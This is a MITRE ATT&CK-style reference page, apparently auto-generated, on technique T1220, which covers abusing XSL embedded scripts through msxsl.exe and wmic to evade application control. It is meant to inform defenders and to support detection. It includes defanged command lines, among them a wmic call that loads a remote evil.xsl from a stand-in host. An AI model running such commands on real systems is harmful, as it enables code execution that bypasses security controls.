---
title: "XSL Script Processing"
mitre_id: "T1220"
type: "technique"
stix_id: "attack-pattern--ebbe170d-aa74-4946-8511-9921243415a3"
created: "2018-10-17T00:14:20.652Z"
modified: "2026-04-15T22:53:58.559Z"
version: "2.0"
domains:
  - "enterprise-attack"
contributors:
  - "Avneet Singh"
  - "Casey Smith"
  - "Praetorian"
source: "MITRE ATT&CK Enterprise"
source_url: "https://raw.githubusercontent.com/mitre-attack/attack-stix-data/master/enterprise-attack/enterprise-attack.json"
mitre_url: "https://attack.mitre.org/techniques/T1220"
external_references:
  - source_name: "mitre-attack"
    external_id: "T1220"
    url: "https://attack.mitre.org/techniques/T1220"
  - source_name: "Reaqta MSXSL Spearphishing MAR 2018"
    url: "https://reaqta.com/2018/03/spear-phishing-campaign-leveraging-msxsl/"
  - source_name: "LOLBAS Wmic"
    url: "https://lolbas-project.github.io/lolbas/Binaries/Wmic/"
  - source_name: "Microsoft msxsl.exe"
    url: "https://web.archive.org/web/20190508171106/https://www.microsoft.com/en-us/download/details.aspx?id=21714"
  - source_name: "Penetration Testing Lab MSXSL July 2017"
    url: "https://pentestlab.blog/2017/07/06/applocker-bypass-msxsl/"
  - source_name: "XSL Bypass Mar 2019"
    url: "https://medium.com/@threathuntingteam/msxsl-exe-and-wmic-exe-a-way-to-proxy-code-execution-8d524f642b75"
  - source_name: "Microsoft XSLT Script Mar 2017"
    url: "https://docs.microsoft.com/dotnet/standard/data/xml/xslt-stylesheet-scripting-using-msxsl-script"
generated_by: "attackstack build.py"
tags:
  - "mitre/attack"
  - "mitre/technique"
  - "os/windows"
  - "tactic/stealth"
is_subtechnique: false
parent_technique: ""
tactics:
  - "TA0005"
platforms:
  - "Windows"
x_mitre_impact_type: []
data_sources: []
data_components:
  - "DC0016"
  - "DC0032"
tools: []
---

Adversaries may bypass application control and obscure execution of code by embedding scripts inside XSL files. Extensible Stylesheet Language (XSL) files are commonly used to describe the processing and rendering of data within XML files. To support complex operations, the XSL standard includes support for embedded scripting in various languages. ([Microsoft XSLT Script Mar 2017](https://docs.microsoft.com/dotnet/standard/data/xml/xslt-stylesheet-scripting-using-msxsl-script))

Adversaries may abuse this functionality to execute arbitrary files while potentially bypassing application control. Similar to [[kb/mitre/techniques/T1127-trusted-developer-utilities-proxy-execution|Trusted Developer Utilities Proxy Execution]], the Microsoft common line transformation utility binary (msxsl.exe) ([Microsoft msxsl.exe](https://web.archive.org/web/20190508171106/https://www.microsoft.com/en-us/download/details.aspx?id=21714)) can be installed and used to execute malicious JavaScript embedded within local or remote (URL referenced) XSL files. ([Penetration Testing Lab MSXSL July 2017](https://pentestlab.blog/2017/07/06/applocker-bypass-msxsl/)) Since msxsl.exe is not installed by default, an adversary will likely need to package it with dropped files. ([Reaqta MSXSL Spearphishing MAR 2018](https://reaqta.com/2018/03/spear-phishing-campaign-leveraging-msxsl/)) Msxsl.exe takes two main arguments, an XML source file and an XSL stylesheet. Since the XSL file is valid XML, the adversary may call the same XSL file twice. When using msxsl.exe adversaries may also give the XML/XSL files an arbitrary file extension.([XSL Bypass Mar 2019](https://medium.com/@threathuntingteam/msxsl-exe-and-wmic-exe-a-way-to-proxy-code-execution-8d524f642b75))

Command-line examples:([Penetration Testing Lab MSXSL July 2017](https://pentestlab.blog/2017/07/06/applocker-bypass-msxsl/))([XSL Bypass Mar 2019](https://medium.com/@threathuntingteam/msxsl-exe-and-wmic-exe-a-way-to-proxy-code-execution-8d524f642b75))

* `msxsl.exe customers[.]xml script[.]xsl`
* `msxsl.exe script[.]xsl script[.]xsl`
* `msxsl.exe script[.]jpeg script[.]jpeg`

Another variation of this technique, dubbed “Squiblytwo”, involves using [[kb/mitre/techniques/T1047-windows-management-instrumentation|Windows Management Instrumentation]] to invoke JScript or VBScript within an XSL file.([LOLBAS Wmic](https://lolbas-project.github.io/lolbas/Binaries/Wmic/)) This technique can also execute local/remote scripts and, similar to its [[kb/mitre/techniques/T1218.010-regsvr32|Regsvr32]]/ "Squiblydoo" counterpart, leverages a trusted, built-in Windows tool. Adversaries may abuse any alias in [[kb/mitre/techniques/T1047-windows-management-instrumentation|Windows Management Instrumentation]] provided they utilize the /FORMAT switch.([XSL Bypass Mar 2019](https://medium.com/@threathuntingteam/msxsl-exe-and-wmic-exe-a-way-to-proxy-code-execution-8d524f642b75))

Command-line examples:([XSL Bypass Mar 2019](https://medium.com/@threathuntingteam/msxsl-exe-and-wmic-exe-a-way-to-proxy-code-execution-8d524f642b75))([LOLBAS Wmic](https://lolbas-project.github.io/lolbas/Binaries/Wmic/))

* Local File: `wmic process list /FORMAT:evil[.]xsl`
* Remote File: `wmic os get /FORMAT:”https[:]//example[.]com/evil[.]xsl”`

**Tactics:** [[kb/mitre/tactics/TA0005-stealth|TA0005 Stealth]]  
**Technique:** [[kb/mitre/techniques/T1220-xsl-script-processing|T1220 XSL Script Processing]]

- [[ws/mitre/techniques/T1220-xsl-script-processing-note|Note does not exist, click to create]]

## Tools

None.

## Detection

- [DET0205 Detect XSL Script Abuse via msxsl and wmic](https://attack.mitre.org/detectionstrategies/DET0205)

## Data Components

- [[kb/mitre/data-components/DC0016-module-load|DC0016 Module Load]]
- [[kb/mitre/data-components/DC0032-process-creation|DC0032 Process Creation]]

## References

- [Reaqta MSXSL Spearphishing MAR 2018](https://reaqta.com/2018/03/spear-phishing-campaign-leveraging-msxsl/)
- [LOLBAS Wmic](https://lolbas-project.github.io/lolbas/Binaries/Wmic/)
- [Microsoft msxsl.exe](https://web.archive.org/web/20190508171106/https://www.microsoft.com/en-us/download/details.aspx?id=21714)
- [Penetration Testing Lab MSXSL July 2017](https://pentestlab.blog/2017/07/06/applocker-bypass-msxsl/)
- [XSL Bypass Mar 2019](https://medium.com/@threathuntingteam/msxsl-exe-and-wmic-exe-a-way-to-proxy-code-execution-8d524f642b75)
- [Microsoft XSLT Script Mar 2017](https://docs.microsoft.com/dotnet/standard/data/xml/xslt-stylesheet-scripting-using-msxsl-script)
